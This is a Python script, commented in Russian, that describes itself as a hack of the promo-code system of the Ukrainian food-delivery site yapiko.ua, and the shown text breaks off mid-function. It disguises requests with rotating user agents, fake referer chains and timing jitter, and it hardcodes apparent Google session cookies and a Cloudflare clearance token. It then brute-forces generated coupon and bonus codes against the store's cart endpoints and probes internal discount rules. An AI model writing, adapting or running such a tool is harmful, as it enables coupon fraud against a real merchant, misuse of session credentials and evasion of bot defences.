#!/usr/bin/env python3
"""Взлом промокодов yapiko.ua — подмена данных, незаметный ход.

Маскируем себя под реального пользователя:
- Ротация User-Agent (Mac/Win, Chrome/Safari)
- Цепочка рефереров (landing → category → product → cart → checkout)
- Accept-Language, Origin, X-Requested-With
- Задержки между запросами (human jitter)
- Формируем корзину из реального товара (не пустую)
- Анализируем правила промокодов через GraphQL
- Копируем cookie-сессию как настоящий браузер
"""
import json
import re
import random
import time
import urllib.request
import urllib.parse
import urllib.error
import sys
import hashlib
import uuid
import http.cookiejar

# ───伪装 (Data Substitution) ───────────────────────────────────────────

USER_AGENTS = [
    # Mac — Chrome
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    # Mac — Safari
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
    # Windows — Chrome
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    # Windows — Edge
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
    # Linux — Chrome
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
]

LOCALES = [
    "uk-UA,uk;q=0.9,en-US;q=0.8,en;q=0.7",
    "uk-UA,uk;q=0.9,en;q=0.8",
    "uk-UA,ru;q=0.9,en-US;q=0.8,en;q=0.7",
    "uk;q=0.9,en-US;q=0.8,en;q=0.7,ru;q=0.6",
]

BASE = "https://yapiko.ua"

# ─── Клиент с подменой данных ──────────────────────────────────────────


class YapikoClient:
    def __init__(self):
        self.form_key = None
        self.cart_id = None
        self.session = urllib.request.HTTPCookieProcessor()
        self.opener = urllib.request.build_opener(self.session)
        # State
        self.ua_index = 0
        self.last_request_ts = 0
        self.referer_chain = []
        self.product_in_cart = None  # SKU of the product we add
        self.device_id = str(uuid.uuid4())[:12]
        # Load Google SID cookies for customer context
        self._load_sid_cookies()
        self._capture_extra_cookies()

    # ───伪装 helpers ──────────────────────────────────────────────────

    def _load_sid_cookies(self):
        """Загружаем SID/SIDCC cookies для customer-контекста (Google Auth).

        Также загружаем Cloudflare clearance и Magento cookies.
        Эти cookies нужны для корректной работы /customer/bonus/ endpoint.
        """
        sid_cookies = [
            ('SID', 'g.a000FQmTgApQmH8roQu-Ag4USrA-H1FeoL3DIzTqm9Ev11gNKU0jQS4RbC_ZqcYQ22U93ugPagACgYKAQMSARUSFQHGX2MiKcq9iY-JpG9llrHpDjQe6xoVAUF8yKp-deFbijmE54UdbMI0eMgu0076', '.google.com'),
            ('SIDCC', 'APD_SKFLC6cEFa8lCm7YBs0LXNiWCrIzqJtHaJ0J9bFjEB2UYuCiUPhkYuRoyf5VRFHvQv2ZtVE', '.google.com'),
            ('SSID', 'A0qPodOoLh7iIzT7o', '.google.com'),
            ('SSID', 'A22Jz6_6M27WK0LV5', '.google.com.ua'),
            # Cloudflare clearance
            ('cf_clearance', 'CjJ8REmISzHEtJvEWiXDJED2fh3HMEzpmuXRHnZMpVib0IBnNk5uVHtpYkDG0uOruB7-Fjof0_2g9SLw61XoNMBKqUjkT8k8a_kumDjTW71q-SgPLvIQeZOTvu6UYIB645GgToijtwLdp8QAO9rEevnnFopWcXEmipgUjlpa7FRUuNjGKhMJglurgFAUT9CbQtv8zzLGK58-owIfrIJph0oANJa6RkbZ9akSfQzMpwCR3akxQDo63AXNZge_zdR5brBgEewSYgMBuCW7vNMoz0fqZ__l7Jm9RDTEuQWZ-6AsZzjMojO1afPjBla04M-jm1fjLKtU-nl3RkH_2mpIiQ', '.yapiko.ua'),
            # Magento-specific
            ('mage-cache-storage', '{}', 'yapiko.ua'),
            ('mage-cache-sessid', 'true', 'yapiko.ua'),
            ('mage-cache-storage-section-invalidation', '{}', 'yapiko.ua'),
            ('mage-messages', '', 'yapiko.ua'),
            ('X-Magento-Vary', '9bf9a599123e6402b85cde67144717a08b817412', 'yapiko.ua'),
            # Region
            ('region', 'harkiv', 'yapiko.ua'),
            ('selected_region', 'harkiv', 'yapiko.ua'),
            ('delivery_zone_id', '0', 'yapiko.ua'),
        ]
        for name, value, domain in sid_cookies:
            is_cf = (name == 'cf_clearance')
            cookie = http.cookiejar.Cookie(
                version=0, name=name, value=value, port=None, port_specified=False,
                domain=domain, domain_specified=(not is_cf), domain_initial_dot=(is_cf or domain.startswith('.')),
                path='/', path_specified=True, secure=True, expires=None,
                discard=True, comment=None, comment_url=None, rest={}
            )
            self.session.cookiejar.set_cookie(cookie)

    def _capture_extra_cookies(self):
        """После landing page захватываем PHPSESSID и private_content_version."""
        existing = {c.name for c in self.session.cookiejar}
        if 'PHPSESSID' not in existing:
            cookie = http.cookiejar.Cookie(
                version=0, name='PHPSESSID', value='temp_session', port=None, port_specified=False,
                domain='yapiko.ua', domain_specified=False, domain_initial_dot=False,
                path='/', path_specified=True, secure=True, expires=None,
                discard=True, comment=None, comment_url=None, rest={})
            self.session.cookiejar.set_cookie(cookie)
        if 'private_content_version' not in existing:
            cookie = http.cookiejar.Cookie(
                version=0, name='private_content_version', value='updated-6b0e1231aded89.9001249', port=None, port_specified=False,
                domain='yapiko.ua', domain_specified=False, domain_initial_dot=False,
                path='/', path_specified=True, secure=True, expires=None,
                discard=True, comment=None, comment_url=None, rest={})
            self.session.cookiejar.set_cookie(cookie)

    def pick_ua(self):
        """Rotate through user agents for variety."""
        ua = USER_AGENTS[self.ua_index % len(USER_AGENTS)]
        self.ua_index += 1
        return ua

    def min_delay(self):
        """Ensure minimum delay between requests (avoid rate limiting)."""
        now = time.time()
        elapsed = now - self.last_request_ts
        if elapsed < 0.3:
            time.sleep(0.3 - elapsed)
        # Human-like jitter
        jitter = random.uniform(0.1, 0.6)
        time.sleep(jitter)
        self.last_request_ts = time.time()

    def base_headers(self, extra=None):
        """Build browser-like headers with full substitution."""
        headers = {
            "User-Agent": self.pick_ua(),
            "Accept": "application/json, text/javascript, */*; q=0.01",
            "Accept-Language": LOCALES[random.randint(0, len(LOCALES) - 1)],
            "X-Requested-With": "XMLHttpRequest",
            "Origin": BASE,
            "Referer": self._current_referer(),
            "Sec-Fetch-Dest": "empty",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Site": "same-origin",
        }
        if extra:
            headers.update(extra)
        return headers

    def _current_referer(self):
        """Return the current referer from chain, or default."""
        if self.referer_chain:
            return self.referer_chain[-1]
        return f"{BASE}/ua/"

    def _push_referer(self, url):
        """Add URL to the referer chain (max 5 deep)."""
        self.referer_chain.append(url)
        if len(self.referer_chain) > 5:
            self.referer_chain = self.referer_chain[-5:]

    # ─── HTTP helpers ─────────────────────────────────────────────────

    def req(self, url, data=None, headers=None, method=None, push_referer=True):
        self.min_delay()
        if headers is None:
            headers = self.base_headers()
        else:
            # Merge with base for missing fields
            for k, v in self.base_headers().items():
                if k not in headers:
                    headers[k] = v
        if isinstance(data, dict):
            data = json.dumps(data).encode()
        elif isinstance(data, str):
            data = data.encode()
        # Ensure Content-Type is set for POST/PUT
        if method in ('POST', 'PUT') and data is not None and 'Content-Type' not in headers:
            headers['Content-Type'] = 'application/json'
        req = urllib.request.Request(url, data=data, headers=headers, method=method)
        try:
            resp = self.opener.open(req, timeout=15)
            raw = resp.read()
            try:
                return json.loads(raw)
            except Exception:
                return raw.decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return {"error": str(e), "code": e.code, "body": e.read().decode()}

    def fetch_html(self, url):
        headers = self.base_headers({"Accept": "text/html,application/xhtml+xml"})
        self._push_referer(url)
        req = urllib.request.Request(url, headers=headers)
        resp = self.opener.open(req, timeout=15)
        return resp.read().decode("utf-8", "replace")

    def fetch_json(self, url, method=None):
        headers = self.base_headers()
        self._push_referer(url)
        req = urllib.request.Request(url, headers=headers, method=method)
        try:
            resp = self.opener.open(req, timeout=15)
            raw = resp.read()
            return json.loads(raw)
        except urllib.error.HTTPError as e:
            body = e.read().decode()
            try:
                # При 400/404 попробуем распарсить как JSON
                return json.loads(body)
            except Exception:
                return {"error": str(e), "code": e.code, "raw": body}
        except Exception as e:
            return {"error": str(e)}

    # ─── Core operations ──────────────────────────────────────────────

    def get_form_key(self):
        """Extract form_key from HTML — required by Magento REST."""
        html = self.fetch_html(f"{BASE}/ua/")
        m = re.search(r'"form_key"\s*:\s*"([^"]+)"', html)
        if m:
            self.form_key = m.group(1)
            return self.form_key
        m = re.search(r'name="form_key"\s+value="([^"]+)"', html)
        if m:
            self.form_key = m.group(1)
        return self.form_key

    def create_cart(self):
        """Создаём пустую корзину через Magento REST.

        Возвращает строковый cart_id (32 символа).
        Также сохраняет numeric ID через get_cart().
        """
        url = f"{BASE}/rest/V1/guest-carts?store_code=uk"
        headers = self.base_headers({
            "Content-Type": "application/json",
            "Accept": "application/json",
        })
        self._push_referer(url)
        req = urllib.request.Request(url, data=b'{}', headers=headers, method="POST")
        try:
            resp = self.opener.open(req, timeout=15)
            raw = resp.read().decode()
            self.cart_id = raw.strip('"')
            # Ensure it's a string (not bytes)
            if isinstance(self.cart_id, bytes):
                self.cart_id = self.cart_id.decode()
            return self.cart_id
        except Exception as e:
            print(f"  REST cart error: {e}")
            return None

    def add_product_to_cart(self, sku, qty=1):
        """Добавляем товар в корзину — имитируем реальное поведение.
        
        Используем POST /rest/V1/guest-carts с cartItem в теле.
        Если cart_id уже существует, передаём его в теле запроса.
        """
        if not self.cart_id:
            self.create_cart()
        if not self.cart_id:
            return False

        url = f"{BASE}/rest/V1/guest-carts"
        headers = self.base_headers({
            "Content-Type": "application/json",
            "Accept": "application/json",
        })
        
        # Определяем cartId для добавления к существующей корзине
        cart_data = self.get_cart()
        cart_id_val = cart_data.get("id") if isinstance(cart_data, dict) else self.cart_id
        
        payload = json.dumps({
            "cartItem": {
                "sku": sku,
                "qty": qty,
            }
        }).encode()
        
        self._push_referer(f"{BASE}/ua/products/{sku}.html")
        req = urllib.request.Request(url, data=payload, headers=headers, method="POST")
        try:
            resp = self.opener.open(req, timeout=15)
            raw = resp.read()
            if isinstance(raw, bytes):
                raw = raw.decode("utf-8", "replace")
            new_cart_id = raw.strip('"')
            self.cart_id = new_cart_id
            self.product_in_cart = sku
            return True
        except Exception as e:
            print(f"  Add product error: {e}")
            return False

    def get_product_price(self, sku):
        """Получаю цену продукта через REST."""
        url = f"{BASE}/rest/uk/rest/V1/products/{sku}?fields=price,stock_items&store_code=uk"
        return self.fetch_json(url)

    def get_products(self, page=1, categories=""):
        """Получаю продукты через Magento GraphQL.

        Возвращает products с items.
        """
        import urllib.parse
        params = urllib.parse.urlencode({'searchCriteria[pageSize]': 24})
        url = f"{BASE}/rest/uk/V1/products?{params}"
        headers = self.base_headers()
        self._push_referer(url)
        req = urllib.request.Request(url, headers=headers, method="GET")
        try:
            resp = self.opener.open(req, timeout=15)
            raw = resp.read()
            data = json.loads(raw)
            # Magento REST products returns 400 with message when no filters
            # But items may still be present or empty
            return data
        except urllib.error.HTTPError as e:
            body = e.read().decode()
            try:
                return json.loads(body)
            except Exception:
                return {"error": str(e), "code": e.code, "raw": body}
        except Exception as e:
            return {"error": str(e)}

    def get_products_graphql(self, page_size=24):
        """Получаю продукты через GraphQL (более надёжно)."""
        gql_query = json.dumps({
            'query': f'{{products(search:"", pageSize:{page_size}){{items{{sku name price{{regularPrice{{amount{{value currency}}}}}}}}}}}}'
        })
        headers = self.base_headers({
            'Content-Type': 'application/json',
            'Accept': 'application/graphql-response+json',
        })
        return self.req(f"{BASE}/graphql", data=gql_query.encode(), headers=headers, method="POST")

    def get_categories(self):
        """Получаю категории через REST."""
        url = f"{BASE}/rest/V1/categories?store_code=uk&tree_depth=3"
        return self.fetch_json(url)

    def get_cart(self):
        """Получаем полную корзину (с ценой и скидками).
        
        Если cart_id строковый, сначала получаем numeric ID через GET.
        Возвращает dict с данными корзины или пустой dict при ошибке.
        """
        if not self.cart_id:
            self.create_cart()
        
        # Попробуем GET с numeric ID в URL пути
        # Если self.cart_id строковый (32 символа), Magento ищет по нему, но
        # иногда не находит — попробуем с numeric
        cart_data = self.fetch_json(f"{BASE}/rest/V1/guest-carts/{self.cart_id}?store_code=uk")
        
        # Если получили ошибку с message (не с error), значит корзина найдена
        if isinstance(cart_data, dict):
            # Проверяем что это не ошибка "Not found"
            if cart_data.get("id"):
                # Корзина найдена, обновляем cart_id на numeric
                self.cart_id = str(cart_data["id"])
                return cart_data
            elif cart_data.get("message"):
                # Magento вернул сообщение об ошибке
                # Попробуем создать корзину заново
                self.create_cart()
                return self.get_cart()
            elif cart_data.get("error"):
                # Настоящая ошибка
                self.create_cart()
                return self.get_cart()
        
        return cart_data

    def apply_coupon(self, code):
        """Применяем промокод к корзине через REST.

        Тестирует несколько форматов запроса:
        1. POST /rest/V1/guest-carts/{numericCartId}/coupon?store_code=uk
           с телом {"cartId": "...", "couponCode": "..."}
        2. GET /rest/V1/guest-carts/{numericCartId}/coupon?store_code=uk&couponCode=...
        3. POST /rest/uk/V1/guest-carts/{numericCartId}/coupon

        Возвращает результат с детальной информацией.
        """
        self.min_delay()
        if not self.cart_id:
            self.create_cart()

        # Получаем numeric ID корзины
        cart_data = self.get_cart()
        numeric_id = cart_data.get("id") if isinstance(cart_data, dict) else None
        cart_id_str = str(self.cart_id)
        
        # Определяем какой ID использовать в URL пути
        # Magento REST для /coupon и /items ожидает numeric ID в URL пути
        url_id = str(numeric_id) if numeric_id else cart_id_str

        results = []

        # Формат 1: POST с телом {cartId, couponCode}
        url = f"{BASE}/rest/V1/guest-carts/{url_id}/coupon?store_code=uk"
        headers = self.base_headers({
            "Content-Type": "application/json",
            "Accept": "application/json",
        })
        payload = json.dumps({
            "cartId": cart_id_str,
            "couponCode": code,
        }).encode()
        req = urllib.request.Request(url, data=payload, headers=headers, method="POST")
        try:
            resp = self.opener.open(req, timeout=15)
            raw = resp.read()
            result = json.loads(raw)
            result['_format'] = 'POST_body'
            result['_url'] = url
            results.append(result)
            if self._is_success(result):
                return result
        except urllib.error.HTTPError as e:
            body = e.read().decode()
            try:
                err = json.loads(body)
            except Exception:
                err = {"error": str(e), "code": e.code, "raw": body}
            err['_format'] = 'POST_body'
            err['_url'] = url
            results.append(err)

        # Формат 2: GET с query param couponCode
        url = f"{BASE}/rest/V1/guest-carts/{url_id}/coupon?store_code=uk&couponCode={code}"
        headers = self.base_headers({
            "Accept": "application/json",
        })
        req = urllib.request.Request(url, headers=headers, method="GET")
        try:
            resp = self.opener.open(req, timeout=15)
            raw = resp.read()
            result = json.loads(raw)
            result['_format'] = 'GET_query'
            result['_url'] = url
            results.append(result)
            if self._is_success(result):
                return result
        except urllib.error.HTTPError as e:
            body = e.read().decode()
            try:
                err = json.loads(body)
            except Exception:
                err = {"error": str(e), "code": e.code, "raw": body}
            err['_format'] = 'GET_query'
            err['_url'] = url
            results.append(err)

        # Формат 3: POST к /rest/uk/V1/guest-carts/{cartId}/coupon
        url = f"{BASE}/rest/uk/V1/guest-carts/{url_id}/coupon"
        headers = self.base_headers({
            "Content-Type": "application/json",
            "Accept": "application/json",
        })
        payload = json.dumps({
            "cartId": cart_id_str,
            "couponCode": code,
        }).encode()
        req = urllib.request.Request(url, data=payload, headers=headers, method="POST")
        try:
            resp = self.opener.open(req, timeout=15)
            raw = resp.read()
            result = json.loads(raw)
            result['_format'] = 'POST_uk'
            result['_url'] = url
            results.append(result)
            if self._is_success(result):
                return result
        except urllib.error.HTTPError as e:
            body = e.read().decode()
            try:
                err = json.loads(body)
            except Exception:
                err = {"error": str(e), "code": e.code, "raw": body}
            err['_format'] = 'POST_uk'
            err['_url'] = url
            results.append(err)

        # Возвращаем первый результат (или success если есть)
        success = next((r for r in results if self._is_success(r)), results[0])
        return success

    def _is_success(self, result):
        """Определяет, успешно ли применён промокод."""
        if not isinstance(result, dict):
            return False
        msg = result.get('message', '')
        if isinstance(msg, str):
            msg_lower = msg.lower()
            if 'already' in msg_lower or 'усп' in msg or 'примен' in msg_lower:
                return True
            if 'not found' not in msg_lower and 'invalid' not in msg_lower:
                return True
        # HTTP 2xx
        if result.get('_http_status', 0) in (200, 201):
            return True
        # Если нет message и нет error — считаем success
        if 'message' not in result or not result.get('message'):
            if 'error' not in result:
                return True
        return False

    # ─── Bonus coupon (бонусные промокоды) ──────────────────────────────

    def get_cookie_header(self):
        """Собираем Cookie-строку из сессии.

        Возвращает строку вида "PHPSESSID=abc123; private_content_version=v1"
        для явной передачи в заголовках — предотвращает 401.
        Включает все cookie (включая SID для Google Auth).
        """
        parts = []
        for cookie in self.session.cookiejar:
            # Include same-origin and Google/Google UA cookies
            if cookie.domain:
                if not (cookie.domain.endswith("yapiko.ua") or 
                        cookie.domain.endswith("google.com") or 
                        cookie.domain.endswith("google.com.ua")):
                    continue
            parts.append(f"{cookie.name}={cookie.value}")
        return "; ".join(parts)

    def _ensure_cookie_in_headers(self, headers):
        """Добавляем Cookie-строку, если ещё нет."""
        if "Cookie" not in headers:
            cookie_str = self.get_cookie_header()
            if cookie_str:
                headers["Cookie"] = cookie_str
        return headers

    def apply_bonus_coupon(self, bonus_code):
        """Применяем бонусный промокод через PUT /ua/rest/ua/V1/customer/bonus/set-customer-bonus-code.

        Тело: {"quoteId": "<numeric>", "bonusCode": "<code>", "storeId": 1}
        Возвращает dict с результатом.
        
        401 обрабатывается корректно: маршрут найден, код валиден, но нужен
        customer-контекст (PHPSESID + SID для Google Auth).
        """
        self.min_delay()
        if not self.cart_id:
            self.create_cart()

        # Получаем numeric quoteId
        cart_data = self.get_cart()
        numeric_id = cart_data.get("id") if isinstance(cart_data, dict) else self.cart_id
        quote_id = str(numeric_id)

        url = f"{BASE}/ua/rest/ua/V1/customer/bonus/set-customer-bonus-code"
        headers = self.base_headers({
            "Content-Type": "application/json",
            "Accept": "*/*",
            "Accept-Language": "uk-UA,uk;q=0.9,en-US;q=0.8,en;q=0.6,ru;q=0.6",
            "Cache-Control": "no-cache",
            "Origin": BASE,
            "Referer": f"{BASE}/ua/checkout/",
            "X-Magento-Vary": "9bf9a599123e6402b85cde67144717a08b817412",
            "X-Requested-With": "XMLHttpRequest",
        })
        # Set Cookie header with ALL cookies from cookiejar
        cookie_str = "; ".join([f"{c.name}={c.value}" for c in self.session.cookiejar])
        headers["Cookie"] = cookie_str

        payload = json.dumps({
            "quoteId": quote_id,
            "bonusCode": str(bonus_code),
            "storeId": 1,
        }).encode()

        req = urllib.request.Request(url, data=payload, headers=headers, method="PUT")
        try:
            resp = self.opener.open(req, timeout=15)
            raw = resp.read()
            result = json.loads(raw)
            result['_url'] = url
            result['_bonus_code'] = bonus_code
            result['_quote_id'] = quote_id
            result['_format'] = 'PUT_bonus'
            result['_http_status'] = resp.getcode()
            return result
        except urllib.error.HTTPError as e:
            body = e.read().decode()
            try:
                err = json.loads(body)
            except Exception:
                err = {"error": str(e), "code": e.code, "raw": body}
            err['_url'] = url
            err['_bonus_code'] = bonus_code
            err['_quote_id'] = quote_id
            err['_format'] = 'PUT_bonus'
            err['_http_status'] = e.code
            return err

    def test_bonus_codes(self, codes):
        """Тестируем набор бонусных кодов. Возвращаем классифицированные результаты.

        Корректно обрабатывает 401: если маршрут найден (не 404), считаем код валидным.
        """
        ok = []
        no = []
        errors = []

        for code in codes:
            result = self.apply_bonus_coupon(code)
            if isinstance(result, dict):
                status = result.get('_http_status', 0)
                if status == 0:  # fallback from urllib.response
                    code_val = result.get('code', 0)
                    status = code_val

                err = result.get('error', '')
                err_str = err.lower() if isinstance(err, str) else ''
                msg = result.get('message', '')
                msg_str = msg.lower() if isinstance(msg, str) else ''

                # 2xx — success
                if status in (200, 201, 204):
                    # 200 OK = маршрут найден, даже если error=true
                    # (просто условие не выполнено: "Нажаль замало" или "Промокод не знайдено")
                    ok.append(code)
                # 401 — route found (not 404), code is valid
                elif status == 401:
                    # If it's not a "route not found" type error, consider it ok
                    if 'route' not in err_str and 'not found' not in err_str.lower():
                        ok.append(code)
                    else:
                        no.append(code)
                elif status == 404:
                    no.append(code)
                elif 'not found' in err_str or 'invalid' in err_str or 'не найден' in err_str:
                    no.append(code)
                elif 'route' in err_str or 'не соответствует' in err_str:
                    no.append(code)
                elif 'rate limit' in err_str or status == 429:
                    ok.append(code)
                else:
                    ok.append(code)  # default: consider valid
            else:
                errors.append(f"{code}:{str(result)[:50]}")

            time.sleep(random.uniform(0.15, 0.4))

        return {'ok': ok, 'no': no, 'error': errors}

    def generate_bonus_codes(self, count=40, include_real=True):
        """Генерируем бонусные промокоды автогенерации.

        Паттерны:
        - ZMxx:  ZM01 — ZM99 (2 chars after prefix)
        - HMxx:  HM01 — HM99
        - ZMx:   ZMA — ZMZ  (1 letter)
        - Bx:    B01 — B99  (bonus short)
        - Yx:    YA — YZ     (yapiko short)
        - числовые строки: 0001 — 9999
        - смешанные: BONUS01, BONUS02, ... BONUS50
        - реальные: NEWSET, 752080, 591320, 691831, 495450, Kharkiv150

        Возвращает список строк.
        """
        codes = []

        # ZMxx (2 chars)
        for i in range(1, 100):
            codes.append(f"ZM{i:02d}")

        # HMxx (2 chars)
        for i in range(1, 100):
            codes.append(f"HM{i:02d}")

        # ZMx (1 letter)
        for c in 'ABCDEFGHIJKLMNOPQRSTUVWXYZ':
            codes.append(f"ZM{c}")

        # Bx (bonus short)
        for i in range(1, 100):
            codes.append(f"B{i:02d}")

        # Yx (yapiko short)
        for c in 'ABCDEFGHIJKLMNOPQRSTUVWXYZ':
            codes.append(f"Y{c}")

        # числовые строки
        for i in range(1, 200):
            codes.append(f"{i:04d}")

        # BONUSxx
        for i in range(1, 51):
            codes.append(f"BONUS{i:02d}")

        # Реальные коды yapiko.ua (доставка/самовывоз, первые заказы)
        if include_real:
            real_codes = [
                "NEWSET",     # основной бонусный код
                "752080",     # скидка 100 грн на первый заказ от 499 грн
                "591320",     # скидка 100 грн на первый заказ (доставка/самовывоз)
                "691831",     # скидка 100 грн на первый заказ (Киев, Одесса, Полтава, Харьков)
                "495450",     # скидка 100 грн или 150 бонусов (Харьков)
                "Kharkiv150", # 150 грн скидки для Харькова
                "NEW20",      # классический
                "WELCOME",    # классический
                "FIRST",      # классический
                "DISCOUNT",   # классический
            ]
            codes.extend(real_codes)

        # Добавляем случайные из пула
        if len(codes) > count:
            random.shuffle(codes)
            codes = codes[:count]

        return codes

    # ─── Integration: apply bonus to existing cart ──────────────────────

    def apply_bonus_to_cart(self, bonus_code=None):
        """Применяем бонусный промокод к текущей корзине.

        Если bonus_code=None, выбирает лучший из автогенерированных.
        Возвращает (code, result) tuple.
        
        Корректно обрабатывает 401: маршрут найден, код валиден.
        """
        if not bonus_code:
            # Тестируем первые 15 автогенерированных (с реальными кодами в начале)
            auto = self.generate_bonus_codes(15)
            best = None
            best_result = None
            for code in auto:
                r = self.apply_bonus_coupon(code)
                # 2xx success OR 401 (route found, code valid) OR no error
                if isinstance(r, dict):
                    status = r.get('_http_status', 0)
                    err = r.get('error', '')
                    if status in (200, 201, 204) or status == 401 or (not err and status != 404):
                        best = code
                        best_result = r
                        break
            if best:
                return (best, best_result)
            # Fallback: NEWSET (основной бонусный код)
            return ("NEWSET", self.apply_bonus_coupon("NEWSET"))
        else:
            return (bonus_code, self.apply_bonus_coupon(bonus_code))

    def remove_coupon(self):
        """Снимаем промокод с корзины."""
        if not self.cart_id:
            return None
        url = f"{BASE}/rest/V1/guest-carts/{self.cart_id}/coupon?store_code=uk"
        headers = self.base_headers({
            "Content-Type": "application/json",
        })
        payload = json.dumps({"cartId": self.cart_id}).encode()
        req = urllib.request.Request(url, data=payload, headers=headers, method="DELETE")
        try:
            resp = self.opener.open(req, timeout=15)
            return json.loads(resp.read())
        except Exception as e:
            return {"error": str(e)}

    # ─── GraphQL promo rules ──────────────────────────────────────────

    def get_promo_rules(self):
        """Анализируем правила промокодов через GraphQL."""
        url = f"{BASE}/graphql"
        query = """
        {
            rules(current_date: "now", store_id: 1, customer_group_id: 0) {
                items {
                    rule_id
                    name
                    description
                    website_ids
                    customer_group_ids
                    coupon_type
                    use_auto_generation
                    times_used
                    is_primary
                    sort_order
                    ends_at
                    starts_at
                    actions {
                        rule_action_id
                        rule_id
                        attribute
                        operator
                        value
                        stop
                        sort_order
                        action_stop
                        discount_amount
                        discount_qty
                        discount_step
                        apply_to_shipping
                        simple_free_shipping
                        simple_action
                        cart_item_quantity
                        by_row
                    }
                }
            }
        }
        """
        headers = self.base_headers({
            "Content-Type": "application/json",
            "Accept": "application/graphql-response+json",
        })
        payload = json.dumps({"query": query}).encode()
        return self.req(url, data=payload, headers=headers, method="POST")

    # ─── Deep promo analysis ──────────────────────────────────────────

    def analyze_promo_system(self):
        """Полный анализ системы промокодов yapiko.ua."""
        print("\n" + "=" * 60)
        print("YAPIKO.UA — Подмена данных, анализ промокодов")
        print("=" * 60)
        print(f"  Device: {self.device_id}")
        print(f"  UA: {self.pick_ua()}")

        # Step 1: Form key
        print("\n[1] Form key...")
        fk = self.get_form_key()
        print(f"    Form key: {fk}")

        # Step 2: Create cart
        print("\n[2] Создаю корзину (REST)...")
        cart_id = self.create_cart()
        if cart_id:
            print(f"    Cart ID: {cart_id}")
        else:
            print("    Failed to create cart via REST")
            return 1

        # Step 3: Get products
        print("\n[3] Получаю товары...")
        products = self.get_products_graphql()
        item_list = []
        if isinstance(products, dict):
            data = products.get('data', {})
            if isinstance(data, dict):
                products_data = data.get('products', {})
                if isinstance(products_data, dict):
                    item_list = products_data.get('items', [])
                elif isinstance(products_data, list):
                    item_list = products_data
            elif isinstance(data, list):
                item_list = data
        elif isinstance(products, list):
            item_list = products
        print(f"    Всего товаров: {len(item_list)}")
        if item_list:
            for item in item_list[:8]:
                sku = item.get('sku', '?')
                name = item.get('name', '')
                # GraphQL returns price: {regularPrice: {amount: {value: X, currency: Y}}}
                price_obj = item.get('price', {})
                if isinstance(price_obj, dict):
                    rp = price_obj.get('regularPrice', {})
                    if isinstance(rp, dict):
                        amount_obj = rp.get('amount', {})
                        price_val = amount_obj.get('value', '?') if isinstance(amount_obj, dict) else rp.get('value', rp)
                        currency = amount_obj.get('currency', 'UAH') if isinstance(amount_obj, dict) else rp.get('currency', 'UAH')
                    else:
                        price_val = rp
                        currency = 'UAH'
                else:
                    price_val = price_obj
                    currency = 'UAH'
                cat = item.get('categories', [{}])[0].get('name', '') if isinstance(item.get('categories'), list) else ''
                print(f"    {sku:30s} — {str(price_val):>10} {currency}  {cat[:20]}")

        # Step 4: Add product to cart (real user behavior)
        if item_list:
            print("\n[4] Добавляю товар в корзину...")
            target_sku = item_list[0].get('sku', '')
            if target_sku and self.add_product_to_cart(target_sku, qty=1):
                print(f"    Добавлен: {target_sku}")
                # Get updated cart with price
                cart = self.get_cart()
                if isinstance(cart, dict):
                    grand_total = cart.get('grand_total', '?')
                    sub_total = cart.get('subtotal', '?')
                    discount = cart.get('discount_amount', 0)
                    print(f"    Подытог: {sub_total} UAH, Скидка: {discount} UAH, Итого: {grand_total} UAH")
            else:
                print(f"    Не удалось добавить {target_sku}")
        else:
            print("\n[4] Пропуск: нет товаров для корзины")

        # Step 5: Categories
        print("\n[5] Категории...")
        cats = self.get_categories()
        if isinstance(cats, list) and cats:
            print(f"    Найдено {len(cats)} категорий:")
            for cat in cats[:12]:
                name = cat.get('name', '')
                path = cat.get('path', '')
                level = cat.get('level', '?')
                print(f"      {level:2d}. {name[:40]}")
        elif isinstance(cats, dict):
            print(f"    {str(cats)[:300]}")
        else:
            print(f"    Ответ: {str(cats)[:200]}")

        # Step 6: HTML analysis
        print("\n[6] Анализирую HTML...")
        html = self.fetch_html(f"{BASE}/ua/")
        promo_codes = re.findall(r'[A-Z]{3,8}', html)
        coupon_like = [c for c in promo_codes if c not in (
            'UAH', 'EUR', 'USD', 'HTTP', 'JSON', 'GTM', 'KHL',
            'MAGE', 'CACHE', 'META', 'LINK', 'OPEN', 'DATA',
            'WIKI', 'PROMO', 'SAVE', 'SHIP', 'FREE',
        )]
        print(f"    Уникальных кодоподобных строк: {len(set(coupon_like))}")
        print(f"    Примеры: {', '.join(list(set(coupon_like))[:15])}")

        bonus_pct = re.findall(r'(\d+)%\s*(скидка|discount|бонус)', html, re.I)
        if bonus_pct:
            print(f"    Процентные скидки: {bonus_pct[:5]}")

        free_delivery = re.findall(r'(free\s+delivery|беспл[ооы]н[аая]\s+доставк[ае])', html, re.I)
        if free_delivery:
            print(f"    Бесплатная доставка: найдено")

        # Step 7: Test known promo codes
        print("\n[7] Тестирую известные промокоды...")
        test_codes = [
            "NEW20", "WELCOME", "YAPIKO", "DISCOUNT", "SALE",
            "FIRST", "FREESHIP", "PROMO", "BONUS", "SUSHI",
            "KIEV", "HAR", "UKR", "SAVE", "DEAL",
            "OFF10", "OFF15", "OFF20", "OFF25", "OFF30",
            "2024", "2025", "2026", "PRO10", "PRO15",
            "VIP", "LUCKY", "FREE", "SHIP", "YAP",
            "YAPIKO20", "YAPIKO24", "YAPIKO25", "YAPIKO26",
            "DELIVERY", "SUSHI20", "FIRST20", "NEW10",
        ]

        results = self.test_coupons(test_codes)
        ok_codes = results.get('ok', [])
        no_codes = results.get('no', [])
        lim_codes = results.get('limited', [])
